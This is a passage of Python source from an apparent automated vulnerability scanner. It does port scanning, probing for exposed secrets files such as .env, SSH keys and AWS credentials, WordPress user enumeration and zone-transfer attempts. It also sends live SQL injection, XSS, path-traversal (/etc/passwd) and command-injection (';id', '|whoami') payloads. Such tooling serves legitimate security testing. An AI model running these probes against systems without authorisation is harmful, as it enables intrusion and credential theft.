        return f"{m.group(1)} {m.group(2)}"
    m2 = re.search(r"(SSH-\d\.\d-[^\r\n]+)", banner)
    if m2:
        return m2.group(1)
    first = banner.strip().splitlines()[0] if banner.strip() else ""
    return first[:120]


async def _probe_port(host: str, port: int, timeout: float) -> dict[str, Any] | None:
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(host, port), timeout=timeout
        )
    except (asyncio.TimeoutError, OSError):
        return None

    banner = ""
    try:
        probe = _BANNER_PROBES.get(port)
        if probe:
            writer.write(probe.replace(b"{host}", host.encode()))
            await writer.drain()
        try:
            raw = await asyncio.wait_for(reader.read(512), timeout=min(timeout, 1.5))
            banner = raw.decode("latin-1", errors="replace")
        except (asyncio.TimeoutError, OSError):
            banner = ""
    except OSError:
        pass
    finally:
        try:
            writer.close()
            await asyncio.wait_for(writer.wait_closed(), timeout=1.0)
        except Exception:
            pass

    return {
        "port": port,
        "state": "open",
        "service": SERVICE_BY_PORT.get(port, "unknown"),
        "version": _version_from_banner(banner),
        "banner": banner.strip()[:200],
    }


async def tcp_port_scan(
    host: str,
    profile: str = "quick",
    timeout: float = 1.0,
    concurrency: int = 200,
) -> list[dict[str, Any]]:
    """Real TCP connect scan with banner grabbing. Returns only open ports."""
    name = host_of(host)
    ports = STANDARD_PORTS if profile in ("standard", "service_detection") else QUICK_PORTS
    sem = asyncio.Semaphore(concurrency)

    async def _one(p: int) -> dict[str, Any] | None:
        async with sem:
            return await _probe_port(name, p, timeout)

    results = await asyncio.gather(*[_one(p) for p in ports], return_exceptions=True)
    return [r for r in results if isinstance(r, dict)]


async def check_ports(host: str, ports: Iterable[int], timeout: float = 1.0) -> list[int]:
    """Return which of the given ports are actually open."""
    name = host_of(host)
    tasks = [asyncio.to_thread(_tcp_quick, name, p, timeout) for p in ports]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    return [p for p, ok in zip(ports, results) if ok is True]


def _tcp_quick(host: str, port: int, timeout: float) -> bool:
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except OSError:
        return False


# ── Content discovery ───────────────────────────────────────────────────────

_SOFT_404_LEN_TOLERANCE = 80


def _looks_like_error_page(body: str, status: int) -> bool:
    if status == 404:
        return True
    low = (body or "")[:4000].lower()
    markers = (
        "404 not found", "page not found", "not found</h1>", "does not exist",
        "cannot be found", "no such file",
    )
    return any(m in low for m in markers)


async def discover_content(
    url: str,
    words: list[str] | None = None,
    timeout: float = 6.0,
    concurrency: int = 12,
) -> list[dict[str, Any]]:
    """Real wordlist content discovery, walked once per scan window."""
    key = ("discover_content", base_url(url), tuple(words or CONTENT_WORDS),
           timeout, concurrency)
    cached = _cache_get(key)
    if cached is not None:
        return cached
    found = await _discover_content_uncached(url, words, timeout, concurrency)
    _cache_put(key, found)
    return found


async def _discover_content_uncached(
    url: str,
    words: list[str] | None = None,
    timeout: float = 6.0,
    concurrency: int = 12,
) -> list[dict[str, Any]]:
    """Real wordlist-based content discovery (soft-404 aware)."""
    root = base_url(url)
    words = words or CONTENT_WORDS
    sem = asyncio.Semaphore(concurrency)

    # Use the same MAX_BODY limit as _sweep_get — capping baseline at 4096 broke
    # soft-404 comparison on every SPA / custom-404 page larger than 4 KB.
    baseline = await http_request(
        f"{root}/kaliai-{random.randint(100000, 999999)}", timeout=timeout
    )
    baseline_len = baseline["body_len"] if baseline["status"] in (200, 403) else -1
    baseline_head = re.sub(r"\s+", " ", (baseline.get("body") or "")[:1000]).strip().lower()

    async def _one(word: str) -> dict[str, Any] | None:
        path = "/" + word.lstrip("/")
        async with sem:
            res = await _sweep_get(root + path, timeout)
        status = res["status"]
        if status not in (200, 204, 301, 302, 307, 401, 403):
            return None
        if status == 200:
            if _looks_like_error_page(res["body"], status):
                return None
            if baseline_len >= 0 and abs(res["body_len"] - baseline_len) <= _SOFT_404_LEN_TOLERANCE:
                return None
            if baseline_len >= 0 and baseline_head:
                res_head = re.sub(r"\s+", " ", (res.get("body") or "")[:1000]).strip().lower()
                if res_head == baseline_head:
                    return None
        return {
            "path": path,
            "status": status,
            "size": res["body_len"],
            "redirect": next(
                (v for k, v in res["headers"].items() if k.lower() == "location"), ""
            ),
        }

    results = await asyncio.gather(*[_one(w) for w in words], return_exceptions=True)
    found = [r for r in results if isinstance(r, dict)]
    return sorted(found, key=lambda r: (r["status"], r["path"]))


async def exposed_files(url: str, timeout: float = 6.0) -> list[dict[str, Any]]:
    """Check for sensitive reachable files, swept once per scan window."""
    key = ("exposed_files", base_url(url), timeout)
    cached = _cache_get(key)
    if cached is not None:
        return cached
    hits = await _exposed_files_uncached(url, timeout)
    _cache_put(key, hits)
    return hits


async def _exposed_files_uncached(
    url: str, timeout: float = 6.0
) -> list[dict[str, Any]]:
    """Probe every sensitive path and keep only what the target really served."""
    root = base_url(url)
    sem = asyncio.Semaphore(12)
    markers = {
        "/.git/HEAD": ("ref:", "dir: "),
        "/.git/config": ("[core]", "repositoryformatversion"),
        "/.env": ("=", "APP_KEY", "DB_"),
        "/.env.local": ("=",),
        "/phpinfo.php": ("phpinfo()", "PHP Version", "PHP License"),
        "/info.php": ("phpinfo()", "PHP Version"),
        "/server-status": ("Apache Server Status",),
        "/server-info": ("Apache Server Information",),
        "/actuator/env": ("propertySources", "activeProfiles"),
        "/actuator/heapdump": ("JAVA PROFILE",),
        "/id_rsa": ("BEGIN RSA PRIVATE KEY", "BEGIN OPENSSH PRIVATE KEY"),
        "/.ssh/id_rsa": ("BEGIN RSA PRIVATE KEY", "BEGIN OPENSSH PRIVATE KEY"),
        "/.aws/credentials": ("aws_access_key_id",),
        "/web.config": ("<configuration",),
        "/crossdomain.xml": ("<cross-domain-policy",),
        "/composer.json": ("\"require\"", "\"name\""),
        "/Dockerfile": ("FROM ",),
        "/docker-compose.yml": ("services:", "version:"),
        "/swagger.json": ("\"swagger\"", "\"openapi\""),
        "/openapi.json": ("\"openapi\"",),
        "/jmx-console/": ("JBoss", "JMX"),
    }

    async def _one(path: str) -> dict[str, Any] | None:
        async with sem:
            res = await _sweep_get(root + path, timeout)
        status = res["status"]
        if status == 403:
            return {"path": path, "status": 403, "confirmed": False,
                    "note": "present but access denied"}
        if status != 200:
            return None
        expected = markers.get(path)
        body = res["body"]
        if expected is None:
            if _looks_like_error_page(body, status):
                return None
        elif not any(m.lower() in body.lower() for m in expected):
            return None

        confirmed = expected is not None
        return {
            "path": path,
            "status": status,
            "size": res["body_len"],
            "confirmed": confirmed,
            "snippet": re.sub(r"\s+", " ", body[:200]).strip(),
        }

    results = await asyncio.gather(*[_one(p) for p in SENSITIVE_PATHS], return_exceptions=True)
    return [r for r in results if isinstance(r, dict)]


# ── Subdomain enumeration ───────────────────────────────────────────────────

def _resolve(name: str) -> str | None:
    try:
        return socket.gethostbyname(name)
    except Exception:
        return None


async def enumerate_subdomains(domain: str, timeout: float = 15.0) -> list[str]:
    """Passive (crt.sh) + active (DNS brute-force) subdomain enumeration."""
    apex = host_of(domain).lower().lstrip(".")
    found: set[str] = set()

    # Passive: certificate transparency logs
    try:
        crt_url = f"https://crt.sh/?q=%25.{urllib.parse.quote(apex)}&output=json"
        res = await http_request(crt_url, timeout=timeout, body_limit=2_000_000)
        if res["status"] == 200 and res["body"].strip().startswith("["):
            for entry in json.loads(res["body"]):
                for name in str(entry.get("name_value", "")).splitlines():
                    name = name.strip().lower().lstrip("*.")
                    if name.endswith(apex) and "@" not in name:
                        found.add(name)
    except Exception:
        pass

    # Active: DNS brute-force of common labels
    sem = asyncio.Semaphore(40)

    async def _one(label: str) -> None:
        candidate = f"{label}.{apex}"
        async with sem:
            ip = await asyncio.to_thread(_resolve, candidate)
        if ip:
            found.add(candidate)

    await asyncio.gather(*[_one(w) for w in SUBDOMAIN_WORDS], return_exceptions=True)
    found.add(apex)
    return sorted(found)


# ── WordPress ───────────────────────────────────────────────────────────────

async def wordpress_scan(url: str, timeout: float = 8.0) -> dict[str, Any]:
    """Real WordPress detection, version fingerprint and user enumeration."""
    root = base_url(url)
    probe = await probe_http(root, timeout=timeout)
    body = probe.get("body") or ""
    blob = body + "\n" + probe.get("generator", "")

    is_wp = bool(re.search(r"/wp-content/|/wp-includes/|wp-json|WordPress", blob, re.IGNORECASE))
    version = ""
    m = re.search(r"WordPress\s*(\d+\.\d+(?:\.\d+)?)", probe.get("generator", "") or blob, re.IGNORECASE)
    if m:
        version = m.group(1)

    if not version:
        readme = await http_request(f"{root}/readme.html", timeout=timeout, body_limit=65536)
        if readme["status"] == 200:
            is_wp = is_wp or "wordpress" in readme["body"].lower()
            m = re.search(r"[Vv]ersion\s*(\d+\.\d+(?:\.\d+)?)", readme["body"])
            if m:
                version = m.group(1)

    users: list[str] = []
    api = await http_request(f"{root}/wp-json/wp/v2/users", timeout=timeout, body_limit=65536)
    if api["status"] == 200:
        try:
            for user in json.loads(api["body"]):
                if isinstance(user, dict) and user.get("slug"):
                    users.append(user["slug"])
        except Exception:
            pass

    plugins = sorted(set(re.findall(r"/wp-content/plugins/([A-Za-z0-9_\-.]+)/", body)))
    themes = sorted(set(re.findall(r"/wp-content/themes/([A-Za-z0-9_\-.]+)/", body)))

    findings: list[dict[str, Any]] = []
    xmlrpc = await http_request(f"{root}/xmlrpc.php", timeout=timeout, body_limit=2048)
    if xmlrpc["status"] == 405 or "XML-RPC server accepts POST requests only" in xmlrpc["body"]:
        findings.append({
            "name": "WordPress XML-RPC enabled",
            "severity": "medium",
            "description": "xmlrpc.php accepts requests and can be used for amplified credential "
                           "brute-force (system.multicall) and pingback-based SSRF.",
            "evidence": f"POST/GET {root}/xmlrpc.php -> HTTP {xmlrpc['status']}",
            "remediation": "Disable XML-RPC if it is not required by the site or mobile app.",
        })

    return {
        "tool": "wpscan",
        "mock": False,
        "engine": "python_wordpress",
        "target": root,
        "is_wordpress": is_wp,
        "version": {"number": version} if version else {},
        "plugins": [{"slug": p, "version": {}} for p in plugins[:30]],
        "themes": [{"slug": t, "version": {}} for t in themes[:20]],
        "users": users,
        "findings": findings,
        "scan_time": f"{probe.get('elapsed', 0)}s",
    }


# ── Injection probes ────────────────────────────────────────────────────────

_ERROR_SIGNATURES = (
    "you have an error in your sql syntax", "sql syntax", "mysql_fetch",
    "mysql_num_rows", "warning: mysql", "unclosed quotation mark",
    "quoted string not properly terminated", "ora-01756", "ora-00933",
    "pg_query", "postgresql", "sqlite error", "sqlite3.operationalerror",
    "sqlstate", "odbc sql server driver", "microsoft ole db provider",
    "syntax error at or near", "unterminated quoted string", "pdoexception",
    "system.data.sqlclient", "division by zero",
    # SQLite (node:sqlite, better-sqlite3, python sqlite3 all surface these)
    "sqlite_error", "unrecognized token", "incomplete input",
)


def _with_param(url: str, param: str, value: str) -> str:
    parsed = urllib.parse.urlparse(url)
    query = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
    replaced = False
    new_query = []
    for k, v in query:
        if k == param:
            new_query.append((k, value))
            replaced = True
        else:
            new_query.append((k, v))
    if not replaced:
        new_query.append((param, value))
    return urllib.parse.urlunparse(
        parsed._replace(query=urllib.parse.urlencode(new_query, quote_via=urllib.parse.quote))
    )


def _params_of(url: str) -> list[str]:
    return [k for k, _ in urllib.parse.parse_qsl(urllib.parse.urlparse(url).query)]


async def _inject_request(
    url: str,
    param: str,
    value: str,
    method: str = "GET",
    form: dict[str, str] | None = None,
    timeout: float = 8.0,
    cookies: dict[str, str] | None = None,
    json_body: dict[str, Any] | None = None,
    headers: dict[str, str] | None = None,
) -> dict[str, Any]:
    """Send one payload through the parameter, as a GET query, form POST, or JSON API POST."""
    if json_body is not None:
        payload = dict(json_body)
        payload[param] = value
        return await http_request(
            url, method=method if method.upper() != "GET" else "POST",
            headers=headers, timeout=timeout, cookies=cookies, json_body=payload,
        )
    if method.upper() == "POST":
        fields = dict(form or {})
        fields[param] = value
        return await http_request(
            url, headers=headers, data=fields, timeout=timeout, cookies=cookies
        )
    return await http_request(
        _with_param(url, param, value), headers=headers, timeout=timeout, cookies=cookies
    )


async def sqli_probe(
    url: str,
    timeout: float = 8.0,
    method: str = "GET",
    form: dict[str, str] | None = None,
    cookies: dict[str, str] | None = None,
    json_body: dict[str, Any] | None = None,
    headers: dict[str, str] | None = None,
) -> dict[str, Any]:
    """Error-based and boolean-based SQL injection detection on a URL, form, or JSON body."""
    if not url.startswith(("http://", "https://")):
        url = f"http://{url}"
    is_post = method.upper() == "POST"
    if json_body is not None:
        params = list(json_body)
    elif is_post:
        params = list(form or {})
    else:
        params = _params_of(url)
    if not params:
        return {"injectable": False, "url": url, "confirmed_params": [], "evidence": [],
                "total_params_tested": 0, "error": "No query parameters to test"}

    if json_body is not None:
        baseline = await http_request(
            url, method=method if is_post else "POST",
            headers=headers, timeout=timeout, cookies=cookies, json_body=json_body,
        )
    elif is_post:
        baseline = await http_request(url, headers=headers, data=form or {}, timeout=timeout, cookies=cookies)
    else:
        baseline = await http_request(url, headers=headers, timeout=timeout, cookies=cookies)
    base_len = baseline["body_len"]

    error_payloads = ["'", '"', "')", "';", "1'", "1\"", "' OR '1'='1"]
    boolean_pairs = [
        ("' AND '1'='1", "' AND '1'='2"),
        ("1 AND 1=1", "1 AND 1=2"),
        ("1' AND '1'='1", "1' AND '1'='2"),
        ("' OR '1'='1' -- -", "' OR '1'='2' -- -"),
    ]

    confirmed: list[str] = []
    evidence: list[dict[str, Any]] = []

    for param in params:
        for payload in error_payloads:
            probe_url = url if (is_post or json_body is not None) else _with_param(url, param, payload)
            res = await _inject_request(url, param, payload, method, form, timeout, cookies, json_body, headers)
            low = res["body"].lower()
            hit = next((sig for sig in _ERROR_SIGNATURES if sig in low), None)
            if hit:
                confirmed.append(param)
                evidence.append({
                    "param": param, "payload": payload, "type": "error-based",
                    "signature": hit, "url": probe_url, "method": method.upper(),
                    "status": res["status"],
                })
                break
        if param in confirmed:
            continue

        for true_payload, false_payload in boolean_pairs:
            t_res = await _inject_request(url, param, true_payload, method, form, timeout, cookies, json_body, headers)
            f_res = await _inject_request(url, param, false_payload, method, form, timeout, cookies, json_body, headers)
            if t_res["status"] == 0 or f_res["status"] == 0:
                continue
            delta = abs(t_res["body_len"] - f_res["body_len"])
            baseline_delta = abs(t_res["body_len"] - base_len)
            if delta > 50 and baseline_delta < delta:
                confirmed.append(param)
                evidence.append({
                    "param": param, "type": "boolean-blind", "method": method.upper(),
                    "true_payload": true_payload, "false_payload": false_payload,
                    "true_len": t_res["body_len"], "false_len": f_res["body_len"],
                    "url": url if (is_post or json_body is not None) else _with_param(url, param, true_payload),
                })
                break

    return {
        "injectable": bool(confirmed),
        "url": url,
        "confirmed_params": confirmed,
        "evidence": evidence,
        "total_params_tested": len(params),
    }


XSS_PAYLOADS: list[str] = [
    "<script>alert(1)</script>",
    "\"><script>alert(1)</script>",
    "'><svg onload=alert(1)>",
    "<img src=x onerror=alert(1)>",
    "javascript:alert(1)",
    "<body onload=alert(1)>",
]


async def xss_probe(
    url: str,
    param: str = "",
    timeout: float = 8.0,
    method: str = "GET",
    form: dict[str, str] | None = None,
    cookies: dict[str, str] | None = None,
    json_body: dict[str, Any] | None = None,
    headers: dict[str, str] | None = None,
) -> dict[str, Any]:
    """Reflected XSS detection: inject payloads and look for unencoded reflection."""
    if not url.startswith(("http://", "https://")):
        url = f"http://{url}"
    is_post = method.upper() == "POST"
    if json_body is not None:
        params = [param] if param else list(json_body)
    elif is_post:
        params = [param] if param else list(form or {})
    else:
        params = [param] if param else _params_of(url)
    if not params:
        params = ["q"]

    reflected: list[dict[str, Any]] = []
    for name in params:
        for payload in XSS_PAYLOADS:
            probe_url = url if (is_post or json_body is not None) else _with_param(url, name, payload)
            res = await _inject_request(url, name, payload, method, form, timeout, cookies, json_body, headers)
            content_type = next(
                (v for k, v in res["headers"].items() if k.lower() == "content-type"), ""
            ).lower()
            if content_type and "html" not in content_type:
                # A reflected payload in text/plain, JSON or XML is not script execution.
                continue
            body = res["body"]
            if payload in body or payload.replace('"', "&quot;") == body:
                # Require the executable form to survive verbatim.
                reflected.append({
                    "parameter": name, "payload": payload, "url": probe_url,
                    "method": method.upper(), "status": res["status"],
                    "context": _reflection_context(body, payload),
                })
                break

    return {
        "xss_found": bool(reflected),
        "url": url,
        "reflected_payloads": reflected,
    }


def _reflection_context(body: str, payload: str) -> str:
    idx = body.find(payload)
    if idx < 0:
        return ""
    start = max(0, idx - 60)
    return re.sub(r"\s+", " ", body[start:idx + len(payload) + 60]).strip()


LFI_PAYLOADS: list[str] = [
    "../../../../etc/passwd",
    "../../../../../../etc/passwd",
    "....//....//....//....//etc/passwd",
    "/etc/passwd",
    "..\\..\\..\\..\\windows\\win.ini",
    "C:\\windows\\win.ini",
    "C:/windows/win.ini",
    "php://filter/convert.base64-encode/resource=index.php",
    "/proc/self/environ",
]

_LFI_SIGNATURES = ("root:x:0:0", "root:*:0:0", "daemon:/usr/sbin", "[fonts]", "[extensions]", "HTTP_USER_AGENT=")


async def lfi_probe(
    url: str,
    param: str = "page",
    timeout: float = 8.0,
    method: str = "GET",
    form: dict[str, str] | None = None,
    cookies: dict[str, str] | None = None,
    json_body: dict[str, Any] | None = None,
    headers: dict[str, str] | None = None,
) -> dict[str, Any]:
    """Local File Inclusion detection using traversal and wrapper payloads."""
    if not url.startswith(("http://", "https://")):
        url = f"http://{url}"
    is_post = method.upper() == "POST"
    if json_body is not None:
        params = [param] if param else list(json_body)
    elif is_post:
        params = [param] if param else list(form or {})
    else:
        params = [param] if param else _params_of(url)
    if not params:
        params = ["page", "file", "path", "include", "view", "template"]

    confirmed: list[dict[str, Any]] = []
    for name in params:
        for payload in LFI_PAYLOADS:
            probe_url = url if (is_post or json_body is not None) else _with_param(url, name, payload)
            res = await _inject_request(url, name, payload, method, form, timeout, cookies, json_body, headers)
            body = res["body"]
            sig = next((s for s in _LFI_SIGNATURES if s in body), None)
            if sig:
                confirmed.append({
                    "parameter": name, "payload": payload, "url": probe_url,
                    "method": method.upper(), "signature": sig,
                    "output_snippet": body[:300],
                })
                break
        if confirmed:
            break

    return {
        "lfi_confirmed": bool(confirmed),
        "url": url,
        "confirmed_payloads": confirmed,
    }


RCE_PAYLOADS: list[str] = [";id", "|id", "$(id)", "`id`", "&&id", ";whoami", "|whoami"]

_RCE_SIGNATURES = (
    re.compile(r"uid=\d+\([\w\-.]+\)\s+gid=\d+"),
    re.compile(r"\b(?:www-data|apache|nginx|nobody|root)\b\s*$", re.IGNORECASE),
    # `whoami` on Windows prints DOMAIN\\user (or NT AUTHORITY\\SYSTEM) on its own line
    re.compile(r"(?m)^\s*(?:[A-Za-z][\w.\-]*\\[\w.$\-]+|nt authority\\[\w$ ]+)\s*$", re.IGNORECASE),
)


async def rce_probe(
    url: str,
    param: str = "cmd",
    timeout: float = 8.0,
    method: str = "GET",
    form: dict[str, str] | None = None,
    cookies: dict[str, str] | None = None,
    json_body: dict[str, Any] | None = None,
    headers: dict[str, str] | None = None,
) -> dict[str, Any]:
    """Command injection detection: inject shell metacharacters and look for command output."""
    if not url.startswith(("http://", "https://")):
        url = f"http://{url}"
    is_post = method.upper() == "POST"
    if json_body is not None:
        params = [param] if param else list(json_body)
    elif is_post:
        params = [param] if param else list(form or {})
    else:
        params = [param] if param else _params_of(url)
    if not params:
        params = ["cmd", "exec", "command", "ping", "host", "ip"]

    confirmed: list[dict[str, Any]] = []
    # A random marker echoed back can only come from the target actually running a
    # shell command: the application itself has no way to know that string.
    marker = f"KALIAI{random.randint(100000, 999999)}"
    marker_payloads = (
        f";echo {marker}", f"|echo {marker}", f"&&echo {marker}", f"&echo {marker}",
    )

    for name in params:
        for payload in RCE_PAYLOADS:
            probe_url = url if (is_post or json_body is not None) else _with_param(url, name, payload)
            res = await _inject_request(url, name, payload, method, form, timeout, cookies, json_body, headers)
            body = res["body"]
            matched = next((rx.pattern for rx in _RCE_SIGNATURES if rx.search(body)), None)
            if matched and payload not in body:
                confirmed.append({
                    "parameter": name, "payload": payload, "url": probe_url,
                    "method": method.upper(), "signature": matched,
                    "output_snippet": body[:300],
                })
                break
        if confirmed:
            break

        for payload in marker_payloads:
            res = await _inject_request(url, name, payload, method, form, timeout, cookies, json_body, headers)
            body = res["body"]
            if marker in body and payload not in body:
                confirmed.append({
                    "parameter": name, "payload": payload,
                    "url": url if (is_post or json_body is not None) else _with_param(url, name, payload),
                    "method": method.upper(),
                    "signature": "unique echo marker executed by the target shell",
                    "output_snippet": body[:300],
                })
                break
        if confirmed:
            break

    return {
        "rce_confirmed": bool(confirmed),
        "url": url,
        "confirmed_payloads": confirmed,
    }


# ── DNS record enumeration ─────────────────────────────────────────────────

async def dns_records(domain: str, timeout: float = 12.0) -> list[dict[str, Any]]:
    """Real DNS record enumeration using DNS-over-HTTPS (works without dig)."""
    apex = host_of(domain)
    records: list[dict[str, Any]] = []
    types = ["A", "AAAA", "MX", "NS", "TXT", "CNAME", "SOA"]

    for rtype in types:
        try:
            url = f"https://dns.google/resolve?name={urllib.parse.quote(apex)}&type={rtype}"
            res = await http_request(url, timeout=timeout, body_limit=65536)
            if res["status"] != 200:
                continue
            data = json.loads(res["body"])
        except Exception:
            continue
        for answer in data.get("Answer", []) or []:
            records.append({
                "type": rtype,
                "name": str(answer.get("name", apex)).rstrip("."),
                "address": str(answer.get("data", "")),
                "ttl": answer.get("TTL", 0),
            })

    # Zone transfer attempt (AXFR) over TCP - reported only when it succeeds.
    try:
        transfer = await asyncio.to_thread(_try_axfr, apex, timeout)
        for name in transfer:
            records.append({"type": "AXFR", "name": name, "address": apex, "ttl": 0})
    except Exception:
        pass

    return records


def _try_axfr(domain: str, timeout: float) -> list[str]:
    """Attempt a DNS zone transfer against the apex nameservers."""
    ns_names: set[str] = set()
    try:
        import subprocess
        out = subprocess.run(
            ["nslookup", "-type=ns", domain],
            capture_output=True, text=True, timeout=min(timeout, 10),
        ).stdout
        for line in out.splitlines():
            if "nameserver" in line.lower() and "=" in line:
                ns_names.add(line.split("=", 1)[1].strip().rstrip("."))
    except Exception:
        return []

    if not ns_names:
        return []

    out: list[str] = []
    for ns in list(ns_names)[:2]:
        try:
            with socket.create_connection((ns.split()[0], 53), timeout=5) as sock:
                sock.sendall(_axfr_query(domain))
                sock.settimeout(5)
                data = b""
                while True:
                    try:
                        chunk = sock.recv(4096)
                    except socket.timeout:
                        break
                    if not chunk:
                        break
                    data += chunk
                    if len(data) > 65535:
                        break
            if len(data) > 12:
                out.append(f"AXFR response {len(data)} bytes from {ns}")
        except Exception:
            continue
    return out


def _axfr_query(domain: str) -> bytes:
    import struct
    tid = random.randint(0, 65535)
    header = struct.pack(">HHHHHH", tid, 0x0000, 1, 0, 0, 0)
    qname = b"".join(bytes([len(p)]) + p.encode() for p in domain.split(".") if p) + b"\x00"
    # QTYPE=252 (AXFR), QCLASS=1 (IN)
    return header + qname + struct.pack(">HH", 252, 1)


# ── Crawler (real attack-surface discovery) ────────────────────────────────

_SKIP_EXTENSIONS = (
    ".png", ".jpg", ".jpeg", ".gif", ".svg", ".ico", ".webp", ".bmp", ".tif",
    ".mp4", ".webm", ".mp3", ".wav", ".avi", ".mov", ".pdf", ".zip", ".gz",
    ".tgz", ".tar", ".rar", ".7z", ".woff", ".woff2", ".ttf", ".eot", ".otf",
    ".css", ".map", ".exe", ".msi", ".dmg", ".apk", ".iso",
)
_SKIP_PREFIXES = ("mailto:", "javascript:", "tel:", "data:", "ftp:", "file:", "#")
_ANCHOR_RE = re.compile(r"""<a\b[^>]*?href\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))""", re.I)
_FORM_RE = re.compile(r"<form\b([^>]*)>(.*?)</form>", re.I | re.S)
_FIELD_RE = re.compile(r"<(input|textarea|select)\b([^>]*)>", re.I | re.S)
_ATTR_RE = re.compile(r"""([a-zA-Z_:][-a-zA-Z0-9_:.]*)\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))""")


def _attrs(raw: str) -> dict[str, str]:
    """Parse tag attributes into a lowercase-keyed dict."""
    out: dict[str, str] = {}
    for match in _ATTR_RE.finditer(raw or ""):
        value = match.group(2)
        if value is None:
            value = match.group(3)
        if value is None:
            value = match.group(4) or ""
        out[match.group(1).lower()] = value
    return out


def parse_forms(body: str, page_url: str) -> list[dict[str, Any]]:
    """Extract the real forms on a page: where they submit, how, and their fields."""
    forms: list[dict[str, Any]] = []
    for match in _FORM_RE.finditer(body or ""):
        attrs = _attrs(match.group(1))
        action = urllib.parse.urljoin(page_url, attrs.get("action") or page_url)
        method = (attrs.get("method") or "GET").upper()
        fields: list[dict[str, str]] = []
        for field_match in _FIELD_RE.finditer(match.group(2)):
            field_attrs = _attrs(field_match.group(2))
            name = field_attrs.get("name", "")
            if not name:
                continue
            fields.append({
                "name": name,
                "type": (field_attrs.get("type") or field_match.group(1)).lower(),
                "value": field_attrs.get("value", ""),
            })
        if not fields:
            continue
        forms.append({
            "page": page_url,
            "action": action,
            "method": "POST" if method == "POST" else "GET",
            "fields": fields,
        })
    return forms


def parse_links(body: str, page_url: str, root_host: str) -> list[str]:
    """Return same-host links found in the body, keeping query strings intact."""
    links: list[str] = []
    seen: set[str] = set()
    for match in _ANCHOR_RE.finditer(body or ""):
        href = (match.group(1) or match.group(2) or match.group(3) or "").strip()
        if not href or href.lower().startswith(_SKIP_PREFIXES):
            continue
        absolute = urllib.parse.urljoin(page_url, href)
        parsed = urllib.parse.urlparse(absolute)
        if parsed.scheme not in ("http", "https"):
            continue
        if (parsed.hostname or "").lower() != root_host.lower():
            continue
        if parsed.path.lower().endswith(_SKIP_EXTENSIONS):
            continue
        clean = urllib.parse.urlunparse(parsed._replace(fragment=""))
        if clean in seen:
            continue
        seen.add(clean)
        links.append(clean)
    return links


async def crawl_site(
    url: str,
    max_pages: int = 20,
    depth: int = 2,
    timeout: float = 8.0,
    cookies: dict[str, str] | None = None,
) -> dict[str, Any]:
    """Walk a live site and collect its pages, links, forms and injectable parameters.

    Only same-host links are followed, binary assets are skipped, and every page
    is fetched through the shared sweep cache so the attack stage never asks the
    target for a page another probe already read in this assessment.
    """
    root = base_url(url)
    root_host = host_of(url)
    queue: list[tuple[str, int]] = [(root, 0)]
    seen: set[str] = {root}
    pages: list[dict[str, Any]] = []
    forms: list[dict[str, Any]] = []
    query_urls: list[str] = []

    while queue and len(pages) < max_pages:
        current, level = queue.pop(0)
        res = await _sweep_get(current, timeout, cookies)
        if res["status"] == 0:
            continue
        body = res["body"] or ""
        pages.append({
            "url": current,
            "status": res["status"],
            "title": extract_title(body),
            "length": res["body_len"],
            "depth": level,
        })

        page_forms = parse_forms(body, current)
        forms.extend(page_forms)
        for form in page_forms:
            if form["method"] == "GET":
                query_urls.append(form["action"])

        if urllib.parse.urlparse(current).query:
            query_urls.append(current)
        if level >= depth:
            continue

        for link in parse_links(body, current, root_host):
            if link in seen:
                continue
            seen.add(link)
            if urllib.parse.urlparse(link).query:
                query_urls.append(link)
            queue.append((link, level + 1))

    # One entry per (path, parameter set): the same point is not tested twice.
    unique_queries: list[str] = []
    seen_keys: set[tuple[str, tuple[str, ...]]] = set()
    for candidate in query_urls:
        parsed = urllib.parse.urlparse(candidate)
        if not parsed.query:
            continue
        names = tuple(sorted({k for k, _ in urllib.parse.parse_qsl(parsed.query)}))
        key = (f"{parsed.scheme}://{parsed.netloc}{parsed.path}", names)
        if key in seen_keys:
            continue
        seen_keys.add(key)
        unique_queries.append(candidate)

    return {
        "root": root,
        "pages": pages,
        "forms": forms,
        "query_urls": unique_queries,
        "page_count": len(pages),
        "form_count": len(forms),
        "param_url_count": len(unique_queries),
    }


_DEFAULT_API_PATHS: tuple[str, ...] = (
    "/rest/products/search", "/rest/login", "/rest/user/login",
    "/api/login", "/api/products", "/rest/user", "/api/users",
    "/api/search", "/rest/basket", "/rest/orders", "/api/orders",
)


def _api_json_template(path: str) -> dict[str, Any]:
    """Build a representative JSON body template for a discovered API endpoint."""
    low = path.lower()
    if "login" in low or "auth" in low:
        return {"email": "test@test.test", "password": "test"}
    if "search" in low or "track" in low or "feedback" in low:
        return {"q": "test", "query": "test", "search": "test"}
    return {"id": "1", "q": "test"}


def _is_spa_fallback(res: dict[str, Any], baseline_len: int, baseline_head: str, baseline_html: bool) -> bool:
    """Return True if *res* looks like an SPA HTML fallback or soft-404 instead of a real API route."""
    status = int(res.get("status") or 0)
    if status in (0, 404):
        return True
    body = res.get("body") or ""
    if _looks_like_error_page(body, status):
        return True
    ctype = next((v for k, v in (res.get("headers") or {}).items() if k.lower() == "content-type"), "").lower()
    is_json_resp = "json" in ctype or body.lstrip().startswith(("{", "["))
    if status == 200 and not is_json_resp:
        if baseline_len >= 0 and abs(int(res.get("body_len") or 0) - baseline_len) <= _SOFT_404_LEN_TOLERANCE:
            return True
        if baseline_len >= 0 and baseline_head:
            res_head = re.sub(r"\s+", " ", body[:1000]).strip().lower()
            if res_head == baseline_head:
                return True
        if baseline_html and "text/html" in ctype:
            return True
    return False


async def discover_api_surface(
    root: str,
    timeout: float = 8.0,
    cookies: dict[str, str] | None = None,
    extra_routes: list[str] | None = None,
) -> list[dict[str, Any]]:
    """Discover JSON API endpoints behind a single-page app while filtering SPA HTML fallbacks."""
    root = base_url(root)
    try:
        shell = await _sweep_get(root, timeout, cookies)
    except Exception:
        return []
    shell_body = shell.get("body") or ""

    js_routes = await extract_js_endpoints(root, shell_body, timeout=timeout, cookies=cookies)
    specs = await check_api_specs(root, timeout=timeout, cookies=cookies)

    candidate_urls: list[str] = []
    seen_urls: set[str] = set()

    def _add_candidate(raw_path_or_url: str) -> None:
        clean = (raw_path_or_url or "").split("?")[0].rstrip("/")
        if not clean:
            return
        full = clean if clean.startswith(("http://", "https://")) else urllib.parse.urljoin(root + "/", clean.lstrip("/"))
        parsed = urllib.parse.urlparse(full)
